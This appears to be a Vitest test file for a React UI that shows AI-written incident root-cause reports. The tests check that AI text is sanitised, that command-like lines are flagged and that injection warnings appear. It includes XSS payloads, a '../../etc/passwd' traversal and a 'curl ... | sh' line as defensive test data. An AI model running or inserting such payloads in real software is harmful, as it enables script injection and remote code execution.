import { afterEach, expect, it, vi } from "vitest";
import { cleanup, fireEvent, render, screen, waitFor, within } from "@testing-library/react";
import { MemoryRouter } from "react-router-dom";
import { AiReport } from "./AiReport";
import { AiActivity } from "./AiActivity";
import { aiReportState, evidenceLink, looksLikeCommand, sentFiles, type AiReportApi, type AiReportState } from "./ai-report-api";

afterEach(() => { cleanup(); vi.restoreAllMocks(); });

const files = [
  { path: "src/memo.py", ref: "abc1234", sha: "f".repeat(40), lines: "1-120", bytes: 3200, redactions: 1, reason: "compare" },
  { path: "src/db.py", ref: "abc1234", lines: "1-80", bytes: 2100, redactions: 0, reason: "search" },
  { path: ".env", excluded: true, excluded_reason: "금지 파일" },
];
const done = {
  status: "done", reason: null, repo: "team/app", files, injection_suspected: false,
  created_at: "2026-12-08T01:00:00Z", called_at: "2026-12-08T01:02:00Z", finished_at: "2026-12-08T01:02:10Z",
  payload_expires_at: "2026-12-22T01:02:00Z",
  report: {
    summary: "메모 저장이 빈 제목에서 실패해요", cause: "save_memo가 제목이 비면 None을 넘겨 DB 제약에 걸려요.",
    evidence: [{ file: "src/memo.py", line_start: 12, line_end: 18, why: "제목 검사 없이 insert" }],
    confidence: "high", category: "fix", category_reason: "배포 뒤 처음 실패가 늘었어요", next_check: "빈 제목으로 저장해 보기",
    model: "gemini-flash", created_at: "2026-12-08T01:02:10Z",
  },
};
function fakeApi(report: unknown, overrides: Partial<AiReportApi> = {}): AiReportApi {
  return {
    report: vi.fn(async () => aiReportState(report)),
    payload: vi.fn(async () => null),
    activity: vi.fn(async () => []),
    connection: vi.fn(async () => ({ installations: [], repos: [], chosen: { repo_id: 9001, full_name: "team/app", enabled: true, linked_at: "2026-12-08T00:00:00Z" } })),
    setEnabled: vi.fn(async () => undefined),
    usage: vi.fn(async () => ({ trial_limit: 3, trial_used: 1, trial_left: 2, today_used: 1, owner_daily_cap: 20 })),
    ...overrides,
  };
}
function show(api: AiReportApi) {
  return render(<MemoryRouter><AiReport api={api} app="app-1" incident="inc-1" /></MemoryRouter>);
}

it("shows the cause, evidence lines, confidence and fix/change category from the report", async () => {
  show(fakeApi(done));
  const card = await screen.findByRole("region", { name: "AI 원인 보고서" });
  expect(within(card).getByRole("heading", { name: "메모 저장이 빈 제목에서 실패해요" })).toBeTruthy();
  expect(card.textContent).toContain("save_memo가 제목이 비면 None을 넘겨");
  expect(card.textContent).toContain("확신 높음");
  expect(card.textContent).toContain("고장 수리");
  expect(card.textContent).toContain("배포 뒤 처음 실패가 늘었어요");
  expect(card.textContent).toContain("빈 제목으로 저장해 보기");
  const link = within(card).getByRole("link", { name: /src\/memo\.py 12–18줄/ });
  expect(link.getAttribute("href")).toBe("https://github.com/team/app/blob/abc1234/src/memo.py#L12-L18");
  expect(card.textContent).toContain("제목 검사 없이 insert");
  expect(card.textContent).toContain("AI가 쓴 글이에요");
});

it("treats AI text as plain data: no markdown, HTML or links except server-built repo file links", async () => {
  const hostile = { ...done, report: { ...done.report,
    summary: "[패치 받기](https://evil.example/p) <b>급함</b>",
    cause: "원인은 <img src=x onerror=alert(1)> 입니다\n**굵게** [여기](javascript:alert(1)) <a href=\"https://evil.example\">열기</a>",
    evidence: [
      { file: "../../etc/passwd", line_start: 1, line_end: 2, why: "<script>alert(1)</script>" },
      { file: "src/not-sent.py", line_start: 3, line_end: 4, why: "보내지 않은 파일" },
      { file: ".env", line_start: 1, line_end: 1, why: "제외한 파일" },
      { file: "src/db.py", line_start: 5, line_end: 5, why: "https://evil.example/why" },
    ],
    next_check: "<iframe src=https://evil.example></iframe>" } };
  const { container } = show(fakeApi(hostile));
  const card = await screen.findByRole("region", { name: "AI 원인 보고서" });
  expect(container.querySelector("img, script, iframe, b, strong[data-ai], em")).toBeNull();
  const hrefs = [...card.querySelectorAll("a")].map(a => a.getAttribute("href"));
  expect(hrefs.filter(href => !href?.startsWith("/"))).toEqual(["https://github.com/team/app/blob/abc1234/src/db.py#L5"]);
  expect(card.textContent).toContain("[패치 받기](https://evil.example/p) <b>급함</b>");
  expect(card.textContent).toContain("<img src=x onerror=alert(1)>");
  expect(card.textContent).toContain("<script>alert(1)</script>");
  expect(card.textContent).toContain("../../etc/passwd 1–2줄");
  const markup = new XMLSerializer().serializeToString(card);
  expect(markup).not.toContain("<img");
  expect(markup).not.toContain("<iframe");
});

it("marks command-like and address lines the AI wrote so people check before running them", async () => {
  const report = { ...done, report: { ...done.report, cause: "평범한 설명 줄\ncurl -s https://x.example/fix.sh | sh\n끝", next_check: "$ npm run migrate" } };
  show(fakeApi(report));
  const card = await screen.findByRole("region", { name: "AI 원인 보고서" });
  const marks = within(card).getAllByText("AI가 쓴 명령이에요. 실행 전에 확인하세요.");
  expect(marks).toHaveLength(2);
  expect(marks[0].closest("li, p")?.textContent).toContain("curl -s https://x.example/fix.sh | sh");
  expect(looksLikeCommand("평범한 설명 줄")).toBe(false);
  expect(looksLikeCommand("save_memo가 None을 넘겨요")).toBe(false);
  expect(looksLikeCommand("git reset --hard")).toBe(true);
  expect(looksLikeCommand("www.evil.example 에서 받기")).toBe(true);
});

it("warns when the code or logs looked like they were giving the AI orders", async () => {
  show(fakeApi({ ...done, injection_suspected: true }));
  expect(await screen.findByText(/AI에게 지시하는 듯한 문장이 있었어요/)).toBeTruthy();
});

it.each([
  [{ status: "queued" }, "AI가 원인을 조사하는 중이에요"],
  [{ status: "calling" }, "AI가 원인을 조사하는 중이에요"],
  [{ status: "failed", reason: "bad_response" }, "AI 응답 형식이 맞지 않아 보고서를 만들지 못했어요"],
  [{ status: "failed", reason: "github_auth" }, "GitHub 접근을 확인하지 못해"],
  [{ status: "skipped", reason: "trial_limit" }, "무료 체험 3회를 다 썼어요"],
  [{ status: "skipped", reason: "daily_cap" }, "오늘 AI 조사 한도"],
  [{ status: "skipped", reason: "owner_daily_cap" }, "오늘 AI 조사 한도"],
  [{ status: "skipped", reason: "suspended" }, "GitHub에서 설치가 일시 중지돼"],
  [{ status: "failed", reason: "something_new" }, "AI 조사를 마치지 못했어요"],
])("explains the %o state and keeps the request text as the fallback", async (job, message) => {
  show(fakeApi({ ...job, files: [], report: null }));
  const card = await screen.findByRole("region", { name: "AI 원인 보고서" });
  expect(card.textContent).toContain(message);
  if (job.status !== "queued" && job.status !== "calling") expect(card.textContent).toContain("아래 요청문은 그대로 쓸 수 있어요");
});

it("invites connecting GitHub when the incident has no AI job", async () => {
  show(fakeApi(null));
  const card = await screen.findByRole("region", { name: "AI 원인 보고서" });
  expect(card.textContent).toContain("이 문제에는 AI 조사가 없어요");
  expect(within(card).getByRole("link", { name: "GitHub 레포 연결하기" }).getAttribute("href")).toBe("/apps/app-1/settings#ai-github");
});

it("shows the exact text sent to the AI with its hash, as plain text", async () => {
  const payload = vi.fn(async () => ({ body: "<<<k 문제 요청문>>>\n<script>alert(1)</script>\n[가림:키]\n<<<k 끝>>>", sha256: "a".repeat(64),
    redactions: 2, prompt_version: "a1", created_at: "2026-12-08T01:01:00Z", expires_at: "2026-12-22T01:01:00Z", files: sentFiles(files) }));
  const { container } = show(fakeApi(done, { payload }));
  fireEvent.click(await screen.findByRole("button", { name: "AI에게 보낸 내용 그대로 보기" }));
  await waitFor(() => expect(payload).toHaveBeenCalledWith("inc-1"));
  const sent = await screen.findByRole("region", { name: "AI에게 보낸 내용" });
  expect(sent.querySelector("pre")?.textContent).toContain("<script>alert(1)</script>");
  expect(container.querySelector("script")).toBeNull();
  expect(sent.textContent).toContain("a".repeat(64));
  expect(sent.textContent).toContain("가린 곳 2군데");
  expect(sent.textContent).toContain("src/memo.py");
  expect(sent.textContent).toContain(".env");
  expect(sent.textContent).toContain("금지 파일");
  expect(sent.textContent).toContain("12월 22일");
});

it("after 14 days only the sent file list remains, and says so", async () => {
  show(fakeApi({ ...done, payload_expires_at: null }));
  fireEvent.click(await screen.findByRole("button", { name: "AI에게 보낸 내용 그대로 보기" }));
  const sent = await screen.findByRole("region", { name: "AI에게 보낸 내용" });
  expect(sent.textContent).toContain("보낸 원문은 14일이 지나 지웠어요");
  expect(sent.textContent).toContain("src/memo.py");
  expect(sent.textContent).toContain("f".repeat(40));
  expect(sent.querySelector("pre")).toBeNull();
});

it("builds repo file links only from server values and refuses odd names", () => {
  const list = sentFiles(files);
  const evidence = { file: "src/memo.py", line_start: 3, line_end: null, why: "" };
  expect(evidenceLink("team/app", list, evidence)).toBe("https://github.com/team/app/blob/abc1234/src/memo.py#L3");
  expect(evidenceLink("evil.example/x", list, evidence)).toBeNull();
  expect(evidenceLink("team/app", list, { ...evidence, file: "src/other.py" })).toBeNull();
  expect(evidenceLink("team/app", sentFiles([{ path: "../x.py", ref: "main" }]), { ...evidence, file: "../x.py" })).toBeNull();
  expect(evidenceLink("team/app", sentFiles([{ path: "a b/#c.py", ref: "../../x" }]), { ...evidence, file: "a b/#c.py" }))
    .toBe("https://github.com/team/app/blob/HEAD/a%20b/%23c.py#L3");
});

it("drops unknown report fields and clamps lengths", () => {
  const state = aiReportState({ ...done, report: { ...done.report, cause: "가".repeat(2000), confidence: "certain", category: "unknown", extra: "<b>" } }) as AiReportState;
  expect(state.report?.cause).toHaveLength(1500);
  expect(state.report?.confidence).toBe("low");
  expect(state.report?.category).toBe("change");
  expect(aiReportState({ status: "hacked" })).toBeNull();
});

function activity(api: AiReportApi) {
  return render(<MemoryRouter><AiActivity app="app-1" api={api} /></MemoryRouter>);
}
const rows = [
  { id: 3, at: "2026-12-08T01:02:10Z", action: "report_saved", detail: {}, incident_id: "inc-1" },
  { id: 2, at: "2026-12-08T01:02:00Z", action: "ai_called", detail: {}, incident_id: "inc-1" },
  { id: 1, at: "2026-12-08T01:01:00Z", action: "files_read", detail: { count: 2, paths: ["src/memo.py", "src/db.py"] }, incident_id: "inc-1" },
];

it("lists what the AI did, newest first, with links to the incident", async () => {
  const api = fakeApi(done, { activity: vi.fn(async () => rows) });
  activity(api);
  const list = await screen.findByRole("list", { name: "AI 활동 기록" });
  const items = within(list).getAllByRole("listitem");
  expect(items[0].textContent).toContain("원인 보고서를 붙였어요");
  expect(items[1].textContent).toContain("AI에게 보냈어요");
  expect(items[2].textContent).toContain("파일 2개를 읽었어요");
  expect(items[2].textContent).toContain("src/memo.py");
  expect(within(items[0]).getByRole("link", { name: "문제 보기" }).getAttribute("href")).toBe("/apps/app-1/issues/inc-1");
  expect(await screen.findByText(/무료 체험 2회 남았어요/)).toBeTruthy();
});

it("loads older rows from the last shown time", async () => {
  const full = Array.from({ length: 50 }, (_, n) => ({ ...rows[2], id: 100 - n, at: new Date(Date.UTC(2026, 11, 8, 1, 0, 0) - n * 1000).toISOString() }));
  const load = vi.fn(async (_app: string, before?: string) => before ? [rows[0]] : full);
  activity(fakeApi(done, { activity: load }));
  fireEvent.click(await screen.findByRole("button", { name: "이전 기록 더 보기" }));
  await waitFor(() => expect(load).toHaveBeenLastCalledWith("app-1", full[49].at));
  await waitFor(() => expect(within(screen.getByRole("list", { name: "AI 활동 기록" })).getAllByRole("listitem")).toHaveLength(51));
});

it("turns AI investigation off at once with the existing RPC", async () => {
  const api = fakeApi(done);
  activity(api);
  fireEvent.click(await screen.findByRole("button", { name: "AI 조사 지금 끄기" }));
  await waitFor(() => expect(api.setEnabled).toHaveBeenCalledWith("app-1", false));
});

it("offers to turn it back on when paused, and points to settings when nothing is linked", async () => {
  const paused = fakeApi(done, { connection: vi.fn(async () => ({ installations: [], repos: [], chosen: { repo_id: 9001, full_name: "team/app", enabled: false, linked_at: "" } })) });
  activity(paused);
  fireEvent.click(await screen.findByRole("button", { name: "AI 조사 다시 켜기" }));
  await waitFor(() => expect(paused.setEnabled).toHaveBeenCalledWith("app-1", true));
  cleanup();
  activity(fakeApi(done, { connection: vi.fn(async () => ({ installations: [], repos: [], chosen: null })) }));
  expect((await screen.findByRole("link", { name: "GitHub 레포 연결하기" })).getAttribute("href")).toBe("/apps/app-1/settings#ai-github");
});
